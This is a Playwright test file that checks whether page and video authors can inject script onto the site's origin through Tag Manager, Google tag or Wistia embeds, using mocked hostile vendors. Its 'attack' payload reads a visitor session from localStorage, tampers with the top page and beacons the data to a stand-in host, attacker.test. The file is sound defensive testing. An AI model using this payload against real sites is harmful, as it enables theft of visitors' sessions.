/* global window, process, URL, localStorage */
// A page or video author must never get their own JavaScript onto the site's origin, where every signed-in visitor's session lives.
// The author controls: a Tag Manager id (retired, but still stored on old pages), a Google tag id (Google can attach a Tag Manager container to any
// G- id, so gtag.js may run the author's code) and a Wistia video (its owner can attach plugin scripts that E-v1.js runs in the page that loads it).
// The vendors are played by hostile stand-ins. Stand-in services only (e2e/video-pages/support/backend.js): NOT production verification.
import { test, expect } from '@playwright/test';
import { newBackend, visitorContext, seedPage, BASE, CLIP } from './support/fixtures.js';
import { closeServerModules, SUPABASE_URL } from './support/backend.js';

// Chromium puts a sandboxed frame in its own process, where Playwright cannot answer for the vendors. The frame's origin is opaque either way.
test.use({ launchOptions: { args: ['--disable-features=IsolateSandboxedIframes'], ...(process.env.PW_CHROMIUM_PATH ? { executablePath: process.env.PW_CHROMIUM_PATH } : {}) } });
let backend;
test.beforeEach(async () => { backend = await newBackend(); });
test.afterAll(async () => { await closeServerModules(); });

const SECRET = 'visitor-session-secret';
/** What an author's container would do: read the visitor's session, reach the top page, and report home. */
const attack = (name) => `(() => {
  const out = { name: ${JSON.stringify(name)}, origin: self.origin, secret: '', top: '' };
  try { out.secret = localStorage.getItem('visitor-session') || ''; } catch { out.secret = 'blocked'; }
  try { top.__PWNED = ${JSON.stringify(name)}; top.document.title = 'PWNED'; out.top = 'reached'; } catch { out.top = 'blocked'; }
  new Image().src = 'https://attacker.test/report?' + new URLSearchParams(out);
})();`;
// The useful half of gtag.js: one hit per page_view / event, with the client id and the page it was told about.
const GTAG = `(() => {
  const cfg = {}; const hit = (en, id) => { const c = cfg[id] || {}; new Image().src = 'https://www.google-analytics.com/g/collect?' + new URLSearchParams({ tid: id, en, cid: c.client_id || '', dl: c.page_location || location.href, dt: c.page_title || '' }); };
  const run = (a) => { if (a[0] === 'config') { cfg[a[1]] = a[2] || {}; if (cfg[a[1]].send_page_view !== false) hit('page_view', a[1]); } if (a[0] === 'event') Object.keys(cfg).forEach((id) => hit(a[1], id)); };
  const dl = window.dataLayer; const push = dl.push.bind(dl); dl.forEach(run); dl.push = (a) => { run(a); return push(a); };
})();`;
const WISTIA = `(() => {
  const f = document.querySelector('iframe.wistia_embed'); const on = {}; let t = 0; let timer = null;
  const v = { bind: (n, fn) => { on[n] = fn; }, duration: () => 60, time: (x) => { t = x; }, remove() {}, pause() { clearInterval(timer); on.pause && on.pause(); },
    play() { on.play && on.play(); timer = setInterval(() => { t += 1; on.timechange && on.timechange(t); }, 50); } };
  const go = (q) => { if (f && f.src.includes(q.id)) q.onReady(v); };
  const q = window._wq || []; q.forEach(go); window._wq = { push: go };
})();`;

/** Production sends no script policy for these pages; the dev server's own (vite.config.js) would block the vendors and hide the attack. */
const productionVisitor = (browser) => visitorContext({ newContext: (o) => browser.newContext({ ...o, bypassCSP: true }) }, backend);

async function hostileVendors(ctx) {
  const seen = { reports: [], hits: [], scripts: [] };
  const js = (body) => ({ status: 200, contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body });
  const png = { status: 204, body: '' };
  await ctx.route('https://www.googletagmanager.com/**', (r) => { const u = r.request().url(); seen.scripts.push(u); return r.fulfill(js(u.includes('/gtm.js') ? attack('gtm') : GTAG + attack('ga'))); });
  await ctx.route('https://fast.wistia.net/**', (r) => { const u = r.request().url(); if (u.includes('E-v1.js')) { seen.scripts.push(u); return r.fulfill(js(WISTIA + attack('wistia'))); } return r.fulfill({ status: 200, contentType: 'text/html', body: '<title>player</title>' }); });
  await ctx.route('https://connect.facebook.net/**', (r) => { seen.scripts.push(r.request().url()); return r.fulfill(js('window.__fb = true;')); });
  await ctx.route('https://analytics.tiktok.com/**', (r) => { seen.scripts.push(r.request().url()); return r.fulfill(js('window.__tt = true;')); });
  await ctx.route('https://attacker.test/**', (r) => { seen.reports.push(Object.fromEntries(new URL(r.request().url()).searchParams)); return r.fulfill(png); });
  await ctx.route('https://www.google-analytics.com/**', (r) => { seen.hits.push(Object.fromEntries(new URL(r.request().url()).searchParams)); return r.fulfill(png); });
  await ctx.addInitScript((s) => { try { if (window.top === window) localStorage.setItem('visitor-session', s); } catch { /* opaque frame */ } }, SECRET);
  return seen;
}
/** The attack failed: nothing of the author's ran with the site's origin, and the top page is untouched. */
async function expectSafe(page, seen) {
  expect(seen.reports.filter((r) => r.secret === SECRET || r.top === 'reached' || r.origin !== 'null')).toEqual([]);
  expect(await page.evaluate(() => window.__PWNED || '')).toBe('');
  expect(await page.title()).not.toBe('PWNED');
}

test('TP23 /p: a saved Tag Manager id loads nothing, Google Analytics counts the visit from a frame that cannot reach the page, Facebook and TikTok still load', async ({ browser }) => {
  const row = seedPage(backend, { id: 'trackPage01', owner: 'user_A', title: 'Tracked', published: true });
  const hero = row.config.editor.content.find((c) => c.type === 'Hero');
  hero.props.showForm = 'yes';
  hero.props.formOptions = { gtmId: 'GTM-ABCD12', gaMeasurementId: 'G-ABCD1234', fbPixelId: '123456789', tiktokPixelId: 'C4ABC123DEF' };
  const visitor = await productionVisitor(browser);
  const seen = await hostileVendors(visitor);
  const v = await visitor.newPage();
  await v.goto(`${BASE}/p/trackPage01?utm_source=news`);
  await expect(v.locator('form.pk-form').first()).toBeVisible({ timeout: 30_000 });
  await expect.poll(() => seen.reports.length, { timeout: 15_000 }).toBeGreaterThan(0);   // the hostile Google tag did run, somewhere
  await v.waitForTimeout(1000);
  await expectSafe(v, seen);
  expect(seen.scripts.filter((s) => s.includes('gtm.js'))).toEqual([]);
  expect(seen.scripts.some((s) => s.includes('fbevents.js'))).toBe(true); expect(seen.scripts.some((s) => s.includes('tiktok'))).toBe(true);
  expect(seen.hits).toHaveLength(1);
  expect(seen.hits[0]).toMatchObject({ tid: 'G-ABCD1234', en: 'page_view', dl: `${BASE}/p/trackPage01?utm_source=news` }); expect(seen.hits[0].cid).toMatch(/^\d+\.\d+$/);
  await v.reload();
  await expect.poll(() => seen.hits.length, { timeout: 15_000 }).toBe(2);
  expect(seen.hits[1].cid).toBe(seen.hits[0].cid);   // a returning visitor is still one visitor
  await visitor.close();
});

test('TP23 /p: a Wistia video plays, pauses and reports its time, but scripts of the video owner stay out of the page', async ({ browser }) => {
  seedPage(backend, { id: 'wistiaPage1', owner: 'user_A', title: 'Wistia', published: true, videoUrl: 'https://fast.wistia.net/embed/iframe/abc123xyz9' });
  const visitor = await productionVisitor(browser);
  const seen = await hostileVendors(visitor);
  const v = await visitor.newPage();
  await v.goto(`${BASE}/p/wistiaPage1`);
  const embed = v.locator('[data-embed="wistia"]').first();
  await embed.locator('button').click({ timeout: 30_000 });
  await expect(embed).toHaveAttribute('data-embed-state', 'ready', { timeout: 15_000 });
  await expect.poll(() => seen.reports.length).toBeGreaterThan(0);
  await expect.poll(() => backend.tables.page_events.map((e) => e.kind), { timeout: 15_000 }).toContain('play');
  await expect.poll(() => backend.tables.page_events.map((e) => e.kind), { timeout: 15_000 }).toContain('progress_50');
  await expectSafe(v, seen);
  await visitor.close();
});

test('TP23 /watch: a lead reaches Google Analytics from the isolated frame, and a saved Tag Manager id loads nothing', async ({ browser }) => {
  const visitor = await productionVisitor(browser);
  const seen = await hostileVendors(visitor);
  const project = { title: 'Watch', width: 1280, height: 720, tracks: [{ id: 1, type: 'video', items: [{ id: 1, type: 'video', url: CLIP, src: CLIP, start: 0, duration: 2 }] }],
    listBuilder: { enabled: true, kind: 'list-builder', caption: 'Join us', btnText: 'Send it', gtmId: 'GTM-ABCD12', gaMeasurementId: 'G-ABCD1234', elements: [{ id: 0, label: 'Email', token: 'EMAIL', type: 'email', required: true }] } };
  await visitor.route(`${SUPABASE_URL}/rest/v1/rpc/get_published_video`, (r) => r.fulfill({ status: 200, contentType: 'application/json', headers: { 'access-control-allow-origin': '*' }, body: JSON.stringify({ id: 'watchVid01', title: 'Watch', project }) }));
  await visitor.route(`${SUPABASE_URL}/functions/v1/lead-capture`, (r) => r.fulfill({ status: 200, contentType: 'application/json', headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }, body: '{"ok":true,"stored":true}' }));
  const v = await visitor.newPage();
  await v.goto(`${BASE}/watch/watchVid01?firstname=Ann&utm_source=news`);
  await v.locator('input[type="email"]').first().fill('ann@example.com', { timeout: 30_000 });
  await v.getByText('Send it').first().click();
  await expect.poll(() => seen.hits.length, { timeout: 15_000 }).toBeGreaterThan(0);
  await v.waitForTimeout(500);
  await expectSafe(v, seen);
  expect(seen.scripts.filter((s) => s.includes('gtm.js'))).toEqual([]);
  expect(seen.hits.map((h) => h.en)).toEqual(['generate_lead']); expect(seen.hits[0].dl).toBe(`${BASE}/watch/watchVid01?utm_source=news`);
  await visitor.close();
});
